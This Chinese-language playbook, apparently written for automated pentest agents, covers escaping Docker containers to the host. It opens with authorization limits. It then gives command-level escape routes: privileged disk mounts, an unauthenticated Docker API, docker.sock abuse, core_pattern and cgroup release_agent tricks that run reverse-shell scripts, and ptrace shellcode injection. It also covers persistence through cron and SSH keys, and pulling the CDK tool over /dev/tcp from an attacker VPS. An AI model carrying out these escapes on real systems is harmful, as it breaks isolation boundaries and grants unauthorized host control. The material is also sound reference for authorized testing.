---
tech_stack:
- linux
- docker
- k8s
cwe_ids: []
chains_with:
- cmdi
severity_boost: {}
whenToUse: 获得容器内执行后尝试逃逸/提权
preconditions:
- 已获得容器内命令执行
procedure:
- 能力/挂载检查
- 内核与运行时漏洞
- 宿主机可达性确认
stopConditions:
- 无特权且无可用逃逸面
---

# Docker 容器逃逸手册（含 CDK 判定）
> **ID**: M24  <!-- 总索引 references/INDEX.md -->

> 用于 `injection-agent` / `free-attack-agent`（**拿到容器内 shell 之后**——RCE/cmdi/未授权 Docker API 命中并落地 shell 的纵深阶段；web 面本身测不到容器内部，这份是"下一步怎么走"）。
> 素材蒸馏自先知社区《docker逃逸方式总结分享》（k7，2025-03，https://xz.aliyun.com/news/17111）与 CDK（https://github.com/cdk-team/CDK/）。
> 配套：`knowledge-records/docker-api-exposed.json`（R17：2375/2376 未授权 API 探测）、`methodology/chain-correlation.md`（2375→容器逃逸链）、`methodology/ssrf-lateral-cloud.md`（内网 Docker API 横向发现）。

## 0. 边界与证据门槛（先读）

- **逃逸 = 跨系统边界（容器 → 宿主机/内网）**。Web/应用的测试授权通常**不包含**宿主机：默认只做 ①环境判断 ②能力指纹判定（全只读）③把"可逃逸"写进报告建议。**完整逃逸**（挂载宿主盘、写 cron/authorized_keys、反弹 shell）仅在获得宿主主机明确授权 + 对应审批（写/破坏性动作 P4 / 人工确认）后执行。
- 本文所有"判定"命令均为只读，先跑完 §2 指纹表再决定是否深入；每条执行留证据（命令 + 回显，走证据纪律），不静默扩张。
- 持久化动作（cron / SSH 公钥 / core_pattern 写文件）默认**不做**，只证明可达性；要用必须 explicit approval。
- 容器内缺工具（wget/nc/gcc）≠ 死路：判定命令全在 shell 内建/`/proc`；上传受限见 §5 CDK 的 nc 传输。

## 1. 容器环境判断（只读三连）

| 手段 | 特征 |
|---|---|
| `ls / -al` | 根目录存在隐藏文件 **`.dockerenv`** |
| `cat /proc/1/cgroup` | 含 docker/k8s 标识（容器进程 cgroup 路径） |
| `hostname` / 环境变量 | 主机名常带容器 ID（仅参考，非绝对） |

**只有先确认在容器里，本节之后才有意义**；宿主机上没有 `.dockerenv`，`/proc/1/cgroup` 是根 cgroup。

## 2. 能力指纹速查表（先跑这些再选路线）

拿到 shell 后**先收集以下指纹**（全只读），命中哪条走哪节：

| 指纹命令（只读） | 命中判定 | 对应路线 |
|---|---|---|
| `cat /proc/self/status \| grep CapEff` | `CapEff: 0000003fffffffff`（全能力，含 SYS_ADMIN/SYS_PTRACE） | §3.1 特权挂载；部分 cgroup |
| `ls -lah /var/run/docker.sock` | 文件存在 | §3.3 socket 挂载 |
| `find / -name core_pattern` | 找到 **≥2 个**（容器自身 + 宿主挂载） | §3.4 procfs 危险挂载 |
| `cat /proc/mounts \| grep -E 'cgroup \| /proc'` + `mount \| grep -i cgroup` | cgroup **v1** 以 **rw** 挂载 + SYS_ADMIN + `apparmor=unconfined`（容器内读 `/sys/module/apparmor/parameters/enabled` 等辅助） | §3.5 cgroup notify_on_release |
| `capsh --print \| grep cap_sys_ptrace` | 有 `cap_sys_ptrace` | §3.6 ptrace 注入 |
| `ps aux \| grep dockerd` | 能看到宿主 dockerd/非容器进程 | §3.6（共享 pid 命名空间） |
| `command -v docker` | 容器内可调 docker（或 socket 可达） | §3.3 |
| 容器内有能力但无上述痕迹 | 仍可查 `/proc/self/status` 的 `CapBnd`/`NoNewPrivs`、`mount` 列表找奇怪挂载 | 综合 |

> CDK 替你做 §1+§2：`./cdk evaluate` 自动输出 System Info / Mounts / Commands and Capabilities / 可利用模块（见 §5），跑不出再手工。

## 3. 各路线（仅在宿主授权 + 审批后操作）

### 3.1 特权模式（privileged）挂载逃逸
1. `fdisk -l` 找宿主磁盘设备（如 `/dev/vda1`）；
2. `mkdir -p /mnt && mount /dev/vda1 /mnt` → `/mnt/etc/os-release` 判宿主发行版（定 cron 路径，见 §4）；
3. 二选一：写用户 cron 反弹 / 写 `/mnt/root/.ssh/authorized_keys` + 调 `sshd_config`（PubkeyAuthentication yes / PermitRootLogin yes）。
> 坑：直接改宿主 `/etc/crontab` 是**系统级任务**，宿主的 `crontab -l` 不认，弹回来还是容器权限——必须写**用户级** cron 文件（§4）。

### 3.2 Docker API 未授权（2375/2376）
- 判定：`GET http://host:2375/` 返回 `{"message":"page not found"}`（无鉴权 JSON）；`/version` `/info` 可读 → 命中 R17 `docker-api-exposed`；
- 利用（授权内）：`docker -H tcp://host:2375 run -id -v /:/tmp alpine:latest` → `docker -H tcp://host:2375 exec -it <id> sh` → 宿主根在 `/tmp` → §4 落点。
> 内网场景：2375 常在 SSRF 横向清单里（见 ssrf-lateral-cloud.md 端口表）。

### 3.3 Docker Socket 挂载（/var/run/docker.sock 在容器内）
1. §2 确认 socket 存在；
2. 容器内无 docker 则手动装（或从宿主侧带）；
3. `docker run -it -v /:/tmp ubuntu /bin/bash`（新容器挂宿主根）→ `chroot /tmp` 切到宿主文件系统 → §4 落点。

### 3.4 Procfs 危险挂载（core_pattern）
1. §2 确认 `find / -name core_pattern` 有 2 个；找到**宿主挂载的那个**的容器内路径（如 `/test2/proc/sys/kernel/core_pattern`）；
2. 推宿主视角路径：`cat /proc/mounts | tr ',' '\n' | grep workdir` → 得容器 overlay workdir → **work 换成 merged** = 容器在宿主的绝对路径（如 `/var/lib/docker/overlay2/<hash>/merged`）；
3. 在容器可写处放反弹脚本（如 `/tmp/exp.py`），其宿主路径 = `merged` + 容器内路径；
4. 写 `core_pattern`：`echo -e "|/var/lib/docker/overlay2/<hash>/merged/tmp/exp.py \rcore" > /test2/proc/sys/kernel/core_pattern`（**行首 `|`、行尾 `\r` 都是必须的**）；
5. 触发崩溃：容器内跑一个会段错误的程序（gcc 编译 `raise(SIGSEGV)` 之类），宿主内核按 core_pattern 以宿主权限执行 → 反弹宿主 shell。
> core_pattern 以 `|` 开头时按命令行执行、且因共享内核以**宿主权限**运行——这是本路线原理。

### 3.5 Cgroup 配置错误（notify_on_release + release_agent）
利用条件（先核对）：容器内 root + SYS_ADMIN + 无 AppArmor 限制 + **cgroup v1 rw 挂载**。
1. `mkdir /tmp/cg && mount -t cgroup -o memory cgroup /tmp/cg`；
2. `mkdir /tmp/cg/conf && echo 1 > /tmp/cg/conf/notify_on_release`；
3. 宿主路径前缀：从 `/etc/mtab` 解析（`host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)`）；
4. 容器内放脚本 `/cmd`（`#!/bin/sh` 反弹）→ `chmod +x /cmd`；
5. `echo "$host_path/cmd" > /tmp/cg/release_agent`；
6. `echo $$ > /tmp/cg/conf/cgroup.procs` 把当前 shell 放进 conf → `sh -c 'echo > /tmp/cg/conf/cgroup.procs'` 清空触发 → release_agent 以宿主权限跑 `/cmd`。
> 坑：cgroup **v2**（现代发行版默认）没有 notify_on_release 这套，先判 v1；release_agent 必须指向宿主视角绝对路径且脚本可执行。

### 3.6 SYS_PTRACE + 共享 pid 命名空间（--pid=host）
1. §2 确认 `cap_sys_ptrace` + 能看到宿主进程（dockerd）；
2. 取注入源码（如 0x00sec mem_inject `infect.c`），用 msfvenom 生成反弹 shellcode 替换并改 `SHELLCODE_SIZE`；
3. `gcc inject.c -o inject && ./inject <宿主root进程pid>` → 注入到 root 进程 → 获得宿主 shell。
> 高能力要求（SYS_PTRACE + pid=host 同框少见），多数环境跑不到；跑不到就回到 §2 其他指纹。

## 4. cron / SSH 公钥落点通用避坑（血泪）

| 发行版 | 用户 cron 路径 |
|---|---|
| Debian / Ubuntu / CentOS / RedHat 等主流 | `/var/spool/cron/<user>`（root 用户 → `/var/spool/cron/root`） |
| Alpine 等轻量发行版 | `/etc/crontabs/<user>`（root → `/etc/crontabs/root`） |

- **先 `cat <挂载点>/etc/os-release` 判发行版再选路径**；
- 别改 `/etc/crontab`（系统级，`crontab -l` 查用户任务不认——曾经改成功却弹回容器权限的经典坑）；
- 写公钥：`chmod 600 authorized_keys`；宿主 sshd 需 `PubkeyAuthentication yes`、`PermitRootLogin yes`、`AuthorizedKeysFile .ssh/authorized_keys`。

## 5. CDK 一键（工具演示路径）

- 下载 https://github.com/cdk-team/CDK/ → 传入容器；容器无上传手段时：攻击机 `nc -lvp 999 < cdk`，容器内 `cat < /dev/tcp/<vps>/999 > cdk`；
- `./cdk evaluate`：信息收集 + 自动给"Commands and Capabilities / 可利用模块"清单（识别特权模式、socket、未授权 API 等可利用点）；
- 逃逸模块：如特权模式利用模块会自动挂载宿主盘到 `/tmp/cdk_*` → 之后仍走 §4 cron/公钥落点。
- CDK 输出只当**加速判断**用，判定结果仍按 §0 边界处置。

